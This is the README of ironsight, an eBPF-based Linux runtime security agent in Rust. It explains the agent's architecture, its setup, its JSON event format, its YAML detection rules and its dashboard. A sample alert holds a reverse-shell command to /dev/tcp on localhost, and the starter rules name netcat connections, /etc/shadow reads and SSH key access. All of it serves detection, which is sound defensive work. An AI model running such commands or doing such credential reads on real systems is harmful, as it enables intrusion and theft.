# ironsight

**A lightweight eBPF runtime security and observability agent for Linux, written in Rust.**

![Rust](https://img.shields.io/badge/Rust-2024-orange?logo=rust)
![eBPF](https://img.shields.io/badge/eBPF-Aya-blue)
![Linux](https://img.shields.io/badge/Linux-5.8%2B-yellow?logo=linux&logoColor=white)
![License](https://img.shields.io/badge/license-MIT%20%2F%20Apache--2.0-green)

ironsight runs small, verified programs **inside the Linux kernel** to watch security-relevant
activity as it happens, and streams it to a Rust agent with very low overhead. It is similar in
spirit to [Falco](https://falco.org/) and [Tetragon](https://tetragon.io/), built from scratch
to show how such tools work.

> **Status: Phase 7 of 8.** Process executions and exits, opens of sensitive files (filtered
> inside the kernel) and outbound TCP connections are captured, enriched with the process
> tree, user, command line and container ID, and checked against hot-reloaded YAML
> [detection rules](#detection-rules). Events and alerts go to JSON lines (stdout and a file),
> a WebSocket stream, Prometheus [metrics](#outputs) and a live [dashboard](#dashboard).

![ironsight dashboard: a reverse-shell alert with its process lineage](docs/dashboard.jpg)

```console
$ sudo ./target/release/ironsight
[INFO  ironsight] process table loaded: 27 processes
[INFO  ironsight] ironsight running: events as JSON lines on stdout, Ctrl-C to stop
{"type":"open","file":{"path":"/etc/passwd","flags":0,"write":false},"ts_ns":41270062535,"process":{"pid":1175,"ppid":1173,"uid":0,"user":"root","name":"cat","exe":"/usr/bin/cat","cmdline":"cat /etc/passwd","container_id":null},"ancestors":[{"pid":1173,"name":"sh","exe":"/usr/bin/sh"},{"pid":1154,"name":"bash","exe":"/usr/bin/bash"},{"pid":1,"name":"systemd","exe":"/usr/lib/systemd/systemd"}]}
```

---

## Contents

- [How it works](#how-it-works)
- [Quick start](#quick-start)
- [Event format](#event-format)
- [Detection rules](#detection-rules)
- [Outputs](#outputs)
- [Dashboard](#dashboard)
- [Performance](#performance)
- [Design decisions](#design-decisions)
- [Project layout](#project-layout)
- [Development workflow](#development-workflow)
- [Troubleshooting](#troubleshooting)
- [Roadmap](#roadmap)
- [License](#license)

## How it works

```mermaid
flowchart TB
    P["any program (user space)<br/>calls fork() / execve()"]
    subgraph kernel["Linux kernel: eBPF programs and maps"]
        TF["tracepoint<br/>sched_process_fork"]
        M[("PARENTS<br/>LRU hash map")]
        TE["tracepoint<br/>sched_process_exec"]
        RB[("EVENTS<br/>ring buffer")]
    end
    A["ironsight agent (user space, Rust + tokio)<br/>prints one JSON line per event"]
    P -- fork --> TF
    P -- execve --> TE
    TF -- "child → parent" --> M
    M -- "look up parent" --> TE
    TE -- "ExecEvent (296 B)" --> RB
    RB --> A
```

1. **Load.** At startup the agent reads this kernel's tracepoint layouts from tracefs, patches
   the field offsets into the embedded eBPF object, then loads it. The kernel **verifier**
   proves the programs are safe (no crashes, no endless loops, no bad memory reads), and the
   JIT compiles them to native code.
2. **Fork hook.** Every time a process creates a child, `sched_process_fork` stores
   `child pid → parent pid` in an in-kernel LRU hash map.
3. **Exec hook.** Every time a process runs a new program, `sched_process_exec` reserves a slot
   directly in the ring buffer and fills in pid, parent pid (from the map), uid, process name,
   the executed path and a timestamp, then submits it.
4. **Stream.** The agent sleeps on the ring buffer's file descriptor with tokio, wakes when
   data arrives, drains every event, decodes it safely and prints one JSON line per event.

## Quick start

### Requirements

| Need | Why |
|------|-----|
| Linux kernel **5.8+** | BPF ring buffer |
| BTF (`/sys/kernel/btf/vmlinux`) | kernel type info (any modern distro kernel: Ubuntu 20.10+, Fedora 31+, Debian 11+) |
| Rust stable + nightly with `rust-src` | userspace builds on stable; the eBPF crate needs nightly to build `core` for the BPF target |
| `bpf-linker` | links Rust code into a BPF object file |
| root, or `CAP_BPF` + `CAP_PERFMON` | loading programs into the kernel is privileged |

The agent builds and runs **only on Linux** (WSL2 works too). You can edit the code on any OS.

### 1. Install the toolchain (Ubuntu / Debian)

```bash
sudo apt update && sudo apt install -y build-essential pkg-config git curl zstd
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y && . "$HOME/.cargo/env"
rustup toolchain install nightly --component rust-src
# Prebuilt bpf-linker. `cargo install bpf-linker` needs a matching system LLVM and usually fails.
curl -fsSL https://github.com/aya-rs/bpf-linker/releases/latest/download/bpf-linker-$(uname -m)-unknown-linux-musl.tar.zst | tar --zstd -x -C ~/.cargo/bin
```

### 2. Clone and check your machine

```bash
git clone https://github.com/Vedansh2005/ironsight.git && cd ironsight
./scripts/check-env.sh      # OK / MISSING for each requirement, with the exact fix command
```

### 3. Build, test, run

```bash
cargo build --release       # also compiles the eBPF programs and embeds them in the binary
cargo test --release
cargo run --release         # runs through `sudo -E` (see .cargo/config.toml)
```

Open another terminal and run anything (`ls`, `cat /etc/hostname`, `curl …`). Each command
appears as a JSON line. Stop with **Ctrl-C**.

Logs go to **stderr** and events to **stdout**, so you can pipe or save the events:

```bash
sudo ./target/release/ironsight > events.jsonl          # save
sudo ./target/release/ironsight | grep '"comm":"bash"'  # filter
RUST_LOG=debug sudo -E ./target/release/ironsight       # also show the detected offsets
```

## Event format

Every event has these fields:

| Field | Meaning |
|-------|---------|
| `type` | `exec`, `exit`, `open` or `connect` |
| `time` | wall-clock time of the event (UTC, RFC 3339) |
| `ts_ns` | nanoseconds since boot (`CLOCK_BOOTTIME`), for precise ordering |
| `process` | `pid`, `ppid`, `uid`, `user`, `name` (max 15 chars), `exe`, `cmdline`, `container_id` (or `null`) |
| `ancestors` | parent, grandparent, … (up to 8), each `{pid, name, exe}` |

Plus, per type:

| Type | Source | Extra fields |
|------|--------|--------------|
| `exec` | `sched:sched_process_exec` | none: the executed path is `process.exe` |
| `exit` | `sched:sched_process_exit` (main thread only) | none |
| `open` | `syscalls:sys_enter_openat`, **filtered in the kernel** to `/etc/shadow`, `/etc/gshadow`, `/etc/passwd`, `/etc/sudoers*` and any path containing `/.ssh/` | `file`: `path` (as passed, may be relative), `flags` (`O_*` bits), `write` |
| `connect` | `sock:inet_sock_set_state` (TCP, IPv4 and IPv6) | `net`: `saddr`, `sport`, `daddr`, `dport`, `established` (`false` = the attempt failed) |

PIDs are reported **as seen from the agent's PID namespace**, so they match `ps` and `/proc`
wherever the agent runs (host, container, WSL2).

## Detection rules

Rules live in [`rules/default.yaml`](rules/default.yaml). A rule fires when the event type
matches and **every** condition holds; when it does, the agent prints an alert line (and logs
it to stderr):

```yaml
- name: shell_spawned_by_web_server
  description: A web server started a shell. Typical of a web shell or remote code execution.
  severity: high            # low | medium | high | critical
  event: exec               # exec | exit | open | connect
  match:
    - field: process.name
      in: [sh, bash, dash, zsh, ksh, ash]
    - field: parent.name
      in: [nginx, apache2, httpd, node, php-fpm]
```

```json
{"type":"alert","rule":"reverse_shell","severity":"critical","description":"A shell made an outbound network connection, ...","event":{"type":"connect","net":{"daddr":"127.0.0.1","dport":9001,...},"process":{"name":"bash","cmdline":"bash -c bash -i >& /dev/tcp/127.0.0.1/9001 0>&1",...},"ancestors":[...]}}
```

- **Operators** (each takes a list): `in`, `not_in`, `starts_with`, `contains`.
- **Fields:** `process.{name,exe,cmdline,user,uid,container_id}`, `parent.{name,exe}`,
  `ancestors.{name,exe}` (true if *any* ancestor matches), `file.{path,write}` (open),
  `net.{daddr,dport,established}` (connect).
- **Validated on load:** unknown fields or operators, duplicate names, and fields that don't
  exist on the rule's event type (e.g. `file.path` in an `exec` rule) are errors.
- **Hot reload:** the file is checked every 2 s. A broken edit is logged and the previous
  rules stay active, so a typo never leaves the host unprotected.

| Starter rule | Fires on |
|--------------|----------|
| `shell_spawned_by_web_server` | a shell whose parent is nginx, apache, httpd, node or php-fpm |
| `reverse_shell` | a shell making an outbound TCP connection |
| `netcat_connection` | nc / ncat / netcat / socat making an outbound connection |
| `shadow_file_read` | `/etc/shadow` or `/etc/gshadow` opened by anything but login/account tools |
| `account_file_modified` | `/etc/passwd`, `/etc/shadow` or `/etc/sudoers*` opened for writing outside admin tools |
| `ssh_key_access` | a file under `.ssh/` opened by anything but ssh tools |
| `exec_from_tmp` | a program run from `/tmp`, `/var/tmp` or `/dev/shm` |
| `crypto_miner_port` | a connection to a common mining-pool (stratum) port |

Tuning: `shell_spawned_by_web_server` also fires when `npm` (a `node` process) runs a
package script through `sh`, which is expected on a developer machine. Remove `node` from its
parent list there; keep it on servers, where node spawning a shell is suspicious.

The matcher has property-based tests ([proptest](https://github.com/proptest-rs/proptest)):
`not_in` is always the negation of `in`, a rule is exactly the AND of its conditions,
`ancestors.*` matches iff some ancestor does, and the parser never panics on arbitrary input.

## Outputs

```console
$ sudo ./target/release/ironsight --help
Options:
      --rules <RULES>        Detection rules file (YAML); reloaded automatically when it changes [default: rules/default.yaml]
      --log-file <LOG_FILE>  Also append every event and alert as JSON lines to this file
      --listen <LISTEN>      Address for /metrics (Prometheus) and /ws (live event stream) [default: 127.0.0.1:9090]
```

- **JSON lines** on stdout and, with `--log-file`, appended to a file. Each line is an event
  or an alert (`"type":"alert"`); every event has a wall-clock `time` (UTC, RFC 3339).
- **WebSocket** `ws://127.0.0.1:9090/ws` streams the same lines live. A slow client skips
  messages instead of slowing the agent down.
- **Prometheus** `http://127.0.0.1:9090/metrics`:

| Metric | Type | Meaning |
|--------|------|---------|
| `ironsight_events_total{type}` | counter | events received, per type |
| `ironsight_events_per_second{type}` | gauge | events in the last second, per type |
| `ironsight_events_dropped_total` | counter | events lost **in the kernel** because the ring buffer was full |
| `ironsight_ringbuf_backlog_bytes` / `_capacity_bytes` | gauge | unread data in the ring buffer, and its size |
| `ironsight_alerts_total{rule,severity}` | counter | alerts raised |
| `ironsight_processes` / `ironsight_rules_loaded` | gauge | process-table size, active rules |

Dropped events and ring-buffer usage are counted by the eBPF programs themselves (in a
per-CPU `STATS` map), because an event that was dropped never reaches userspace to be counted.
The listener binds to localhost by default, since the stream exposes process details.

## Dashboard

A React + TypeScript page (no UI framework) served by the agent itself at
`http://127.0.0.1:9090/`:

- **Alerts** with severity, newest first; selecting one shows its **process lineage**, from
  the oldest known ancestor down to the process that triggered the rule.
- **Events per second** for the last minute, per event type.
- **Live event feed** with type toggles, text search and pause.

```bash
cd dashboard && npm ci && npm run build && cd ..   # once; the agent serves dashboard/dist
cargo run --release                                  # then open http://127.0.0.1:9090/
```

For development, `npm run dev` in `dashboard/` serves the page with hot reload on
`http://localhost:5173` and proxies `/ws` and `/metrics` to the running agent. The page
batches incoming messages every 250 ms, so a burst of thousands of events costs a few renders,
and it reconnects on its own if the agent restarts. Under WSL2, open the page from Windows at
`http://localhost:9090/`.

## Performance

Measured with [`scripts/bench.sh`](scripts/bench.sh) on a 12-vCPU WSL2 VM; full results and
method in [docs/BENCHMARKS.md](docs/BENCHMARKS.md).

| | |
|---|---|
| Agent memory | ~9 MB RSS |
| Kernel cost per call | file open 0.65 µs (incl. path filter), TCP state change 0.51 µs, exec 6.3 µs |
| In-kernel filtering, open storm | agent CPU 1.6 % vs 11 % of a core without it |
| In-kernel filtering, process churn | 0 events dropped vs 184 499 without it |
| Peak intake (no filter, 12 CPUs) | ~195 000 events/s at 24 % of a core |

Benchmarking also found that waking the agent for every event made a TCP connection storm
~45 % slower; batching ring-buffer wakeups cut the connect hook from 2.6 µs to 0.5 µs per call.

## Design decisions

| Decision | Why | Trade-off |
|----------|-----|-----------|
| **Tracepoints**, not kprobes | stable kernel interface; kprobes hook internal functions that get renamed or inlined | only the fields the tracepoint exposes |
| **BPF ring buffer**, not perf buffer | one buffer shared by all CPUs: less memory, events stay in order, reserve-then-submit with no extra copy | needs kernel 5.8+ |
| **Parent PID from a fork hook** | the exec tracepoint has no ppid; reading `task_struct` from Rust would hard-code struct offsets for one kernel | processes forked before the agent started get `ppid: 0` |
| **LRU hash map** for `PARENTS` | can never fill up or leak memory; the oldest entries are evicted | a very old entry can be evicted on a busy host |
| **Field offsets read at runtime** | tracepoint layouts change: `sched_process_fork.child_pid` is at byte 44 on 5.15 but byte 20 on 6.18 | needs tracefs mounted (it is by default) |
| **Event written straight into the ring buffer** | eBPF stacks are only 512 bytes and the event is 296 bytes | — |
| **Drop instead of block** when the buffer is full | a security agent must never slow the machine down | events can be lost under extreme load (to be measured in Phase 7) |
| **Safe decoding in userspace** | bytes are length-checked and read field by field instead of cast to a struct | slightly more code |
| **Filter file opens in the kernel** | `openat` is one of the most frequent syscalls; only sensitive paths leave the kernel. The matcher lives in `agent-common` so it is unit-tested on the host | relative paths (`cd /etc; cat shadow`) are not matched |
| **Connections in two steps** | at `SYN_SENT` the source port isn't assigned yet; when the handshake ends the code runs in softirq context with the wrong "current" process. So the process is recorded at `SYN_SENT` (map `CONNECTING`) and the event is sent when the socket leaves `SYN_SENT` | one extra map lookup per connection |
| **PIDs translated into the agent's namespace** (`bpf_get_ns_current_pid_tgid`) | kernel tracepoints use global PIDs, but `/proc` inside a container or WSL2 uses namespaced ones; translating in the kernel keeps enrichment correct everywhere | processes outside the agent's namespace are not reported |
| **Process table from events, `/proc` as fallback** | exec/exit events keep it current with no polling; processes started before the agent are loaded lazily from `/proc` | the command line is read from `/proc` after the exec, so a process that exits within microseconds falls back to its executable path |
| **Exit events + a 30 s sweep** | exits remove table entries immediately; the sweep removes any whose exit event was dropped, so memory can't grow without bound | — |
| **Agent ignores itself** (`AGENT_PID`) | its own `/proc` and `/etc/passwd` reads would otherwise become events, and could feed back into more reads | — |

`unsafe` in userspace is limited to two library calls (`setrlimit`, tokio `AsyncFd`
registration), each with a `SAFETY` comment.

## Project layout

```
ironsight/
├── agent/                 userspace agent (binary: ironsight)
│   ├── build.rs           compiles agent-ebpf for the BPF target and embeds it
│   └── src/main.rs        loading, offset detection, ring-buffer reader, JSON output, tests
├── agent-ebpf/            kernel side: no_std Rust compiled to BPF bytecode
│   └── src/main.rs        sched_process_fork + sched_process_exec programs, maps
├── agent-common/          no_std #[repr(C)] types shared by kernel and userspace
│   └── src/lib.rs         ExecEvent
├── dashboard/             React + TypeScript + Vite web UI (placeholder until Phase 6)
├── scripts/check-env.sh   checks a Linux machine has everything needed
└── .cargo/config.toml     makes `cargo run` use sudo
```

The workspace follows the official [aya-template](https://github.com/aya-rs/aya-template):
`agent/build.rs` uses `aya-build` to compile the eBPF crate, so a plain `cargo build` does
everything (no `cargo xtask` needed).

## Development workflow

- **Edit anywhere, run on Linux.** `.gitattributes` forces LF line endings, so files edited on
  Windows still work after `git pull` on Linux.
- **WSL2 on Windows:** `wsl --install -d Ubuntu-24.04`, then follow the Quick start inside it.
  Clone into the Linux filesystem (`~/ironsight`), not `/mnt/c/...`, which is slow.
- **Checks before committing:**

  ```bash
  cargo fmt --all --check
  cargo clippy --release --all-targets -- -D warnings
  cargo test --release
  ```

- **Inspect what is loaded** while the agent runs (needs `bpftool`, from `linux-tools-generic`):

  ```bash
  sudo bpftool prog show | grep -A3 sched_process
  sudo bpftool map show | grep -A1 -E 'EVENTS|PARENTS'
  ```

- **Dashboard:** `cd dashboard && npm install && npm run dev`

## Troubleshooting

| Problem | Fix |
|---------|-----|
| `could not find llvm-config` while installing bpf-linker | use the prebuilt download from the Quick start instead of `cargo install` |
| `Operation not permitted` when running | run with `sudo` (`cargo run` already does) |
| `tracefs format for sched:… not found` | `sudo mount -t tracefs nodev /sys/kernel/tracing` |
| build fails with `rust-src` / `core` errors | `rustup toolchain install nightly --component rust-src` |
| PIDs don't match `ps` | you're in a PID namespace (container, WSL2); see [Event format](#event-format) |

## Roadmap

- [x] **Phase 0:** workspace, toolchain check, smoke-test eBPF program
- [x] **Phase 1:** process exec events with parent PID, through a ring buffer, as JSON
- [x] **Phase 2:** sensitive file opens (filtered in-kernel) and outbound TCP connections
- [x] **Phase 3:** enrichment: process tree, user, command line, container ID
- [x] **Phase 4:** YAML detection rules with hot reload and property-based tests
- [x] **Phase 5:** JSON-lines log, Prometheus metrics, WebSocket stream
- [x] **Phase 6:** React dashboard: live feed, alerts, process tree, events/sec chart
- [x] **Phase 7:** benchmarks: max events/sec, CPU and memory overhead, in-kernel filtering on vs off
- [ ] **Phase 8:** config, Docker + Kubernetes DaemonSet, CI, architecture docs, safe demo attack

## License

Userspace code: [MIT](LICENSE-MIT) or [Apache-2.0](LICENSE-APACHE), at your option.
eBPF code: [MIT](LICENSE-MIT) or [GPL-2.0](LICENSE-GPL2), at your option. The kernel
requires a GPL-compatible license for most BPF helpers.
